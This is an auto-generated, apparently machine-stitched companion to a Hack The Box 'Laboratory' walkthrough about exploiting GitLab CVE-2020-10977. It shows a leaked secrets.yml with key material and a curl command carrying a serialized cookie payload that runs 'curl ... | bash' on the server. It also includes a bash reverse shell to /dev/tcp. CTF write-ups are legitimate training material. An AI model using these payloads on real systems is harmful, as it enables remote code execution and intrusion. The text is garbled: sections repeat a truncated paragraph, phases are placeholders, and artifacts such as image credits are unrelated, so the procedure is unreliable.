# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-470BD2B47C273E2D`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Laboratory/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Laboratory/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon ports: 22/tcp ssh 80/tcp http redirect to https://laboratory.htb/ 443/tcp http DNS:git.laboratory.htb In the original url https://laboratory.htb/, we could not find anything useful. So let's come to git.laboratory.htb Let's just register account and login and we can find a project from exploration. And we can find the version of GitLab in the url https://git.laboratory.htb/help GitLab Community Edition [12.8.1] Gitlab 12.9.0 - Arbitrary File Read (Authenticated) To exploit this vulnerability (CVE-2020-10977), I’ll need to create two projects: After submitting that, expand the menu on the right side, and at the bottom of it I’ll find “Move issue”, where I can select proj2: In the new issue, there’s a file linked at the top just under the issue name: Then we can get the password file. In searching for information about this exploit, I found this repo. The script is pretty slick: h

## Concept

1, Recon ports: 22/tcp ssh 80/tcp http redirect to https://laboratory.htb/ 443/tcp http DNS:git.laboratory.htb In the original url https://laboratory.htb/, we could not find anything useful. So let's come to git.laboratory.htb Let's just register account and login and we can find a project from exploration. And we can find the version of GitLab in the url https://git.laboratory.htb/help GitLab Community Edition [12.8.1] Gitlab 12.9.0 - Arbitrary File Read (Authenticated) To exploit this vulnerability (CVE-2020-10977), I’ll need to create two projects: After submitting that, expand the menu on the right side, and at the bottom of it I’ll find “Move issue”, where I can select proj2: In the new issue, there’s a file linked at the top just under the issue name: Then we can get the password file. In searching for information about this exploit, I found this repo. The script is pretty slick: h

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, file, ghidra, ltrace, git, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
CREDITS.txt

# Image Credits
All images courtesy of Unsplash (https://unsplash.com).
- Martin Grincevschi (https://unsplash.com/photos/uCnOENPOBxM)
- Pete Bellis (https://unsplash.com/photos/eDVQwVMLMgU)
- Ciprian Lipenschi (https://unsplash.com/photos/OULAwYI3AGs)
- Michael Dam (https://unsplash.com/photos/mEZ3PoFGs_k)
- rawpixel.com (https://unsplash.com/photos/izTZ-TtdwCs)
# Video Credits
Video courtesy of Coverr (http://coverr.co).

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
# This file is managed by gitlab-ctl. Manual changes will be        
# erased! To change the contents below, edit /etc/gitlab/gitlab.rb  
# and run `sudo gitlab-ctl reconfigure`.                                         
production:                                                                         
  db_key_base: 627773a77f567a5853a5c6652018f3f6e41d04aa53ed1e0df33c66b04ef0c38b88f402e0e73ba7676e93f1e54e425f74d59528fb35b170a1b9d5ce620bc11838
  secret_key_base: 3231f54b33e0c1ce998113c083528460153b19542a70173b4458a21e845ffa33cc45ca7486fc8ebb6b2727cc02feea4c3adbe2cc7b65003510e4031e164137b3
  otp_key_base: db3432d6fa4c43e68bf7024f3c92fea4eeea1f6be1e6ebd6bb6e40e930f0933068810311dc9f0ec78196faa69e0aac01171d62f4e225d61e0b84263903fd06af
  openid_connect_signing_key: |                                                     
    -----BEGIN RSA PRIVATE KEY-----                                                 
    MIIJKQIBAAKCAgEA5LQnENotwu/SUAshZ9vacrnVeYXrYPJoxkaRc2Q3JpbRcZTu
    YxMJm2+5ZDzaDu5T4xLbcM0BshgOM8N3gMcogz0KUmMD3OGLt90vNBq8Wo/9cSyV
    RnBSnbCl0EzpFeeMBymR8aBm8sRpy7+n9VRawmjX9os25CmBBJB93NnZj8QFJxPt
...[snip]...

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
curl -k "https://git.laboratory.htb/users/sign_in" --cookie "experimentation_subject_id=BAhvOkBBY3RpdmVTdXBwb3J0OjpEZXByZWNhdGlvbjo6RGVwcmVjYXRlZEluc3RhbmNlVmFyaWFibGVQcm94eQk6DkBpbnN0YW5jZW86CEVSQgs6EEBzYWZlX2xldmVsMDoJQHNyY0kiYiNjb2Rpbmc6VVMtQVNDSUkKX2VyYm91dCA9ICsnJzsgX2VyYm91dC48PCgoIGBjdXJsIDEwLjEwLjE0LjY1OjgwL3NoIHwgYmFzaGAgKS50b19zKTsgX2VyYm91dAY6BkVGOg5AZW5jb2RpbmdJdToNRW5jb2RpbmcNVVMtQVNDSUkGOwpGOhNAZnJvemVuX3N0cmluZzA6DkBmaWxlbmFtZTA6DEBsaW5lbm9pADoMQG1ldGhvZDoLcmVzdWx0OglAdmFySSIMQHJlc3VsdAY7CkY6EEBkZXByZWNhdG9ySXU6H0FjdGl2ZVN1cHBvcnQ6OkRlcHJlY2F0aW9uAAY7ClQ=--dab2808d1a9cfde53d6b2579d76dc683dd992158"
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
#!/bin/bash

bash -i >& /dev/tcp/{target_ip}/443 0>&1

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
Main:
  +-- 0.0.0.0/0 3 0 5
     |-- 0.0.0.0
        /0 universe UNICAST
     +-- {target_ip}/8 2 0 2
        +-- {target_ip}/31 1 0 0
           |-- {target_ip}
              /32 link BROADCAST
              /8 host LOCAL
           |-- 127.0.0.1
              /32 host LOCAL
        |-- {target_ip}
           /32 link BROADCAST
     +-- {target_ip}/16 2 0 2
        +-- {target_ip}/30 2 0 2
           |-- {target_ip}
              /32 link BROADCAST
              /16 link UNICAST
           |-- {target_ip}
              /32 host LOCAL
        |-- {target_ip}
           /32 link BROADCAST

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Laboratory/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Laboratory/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
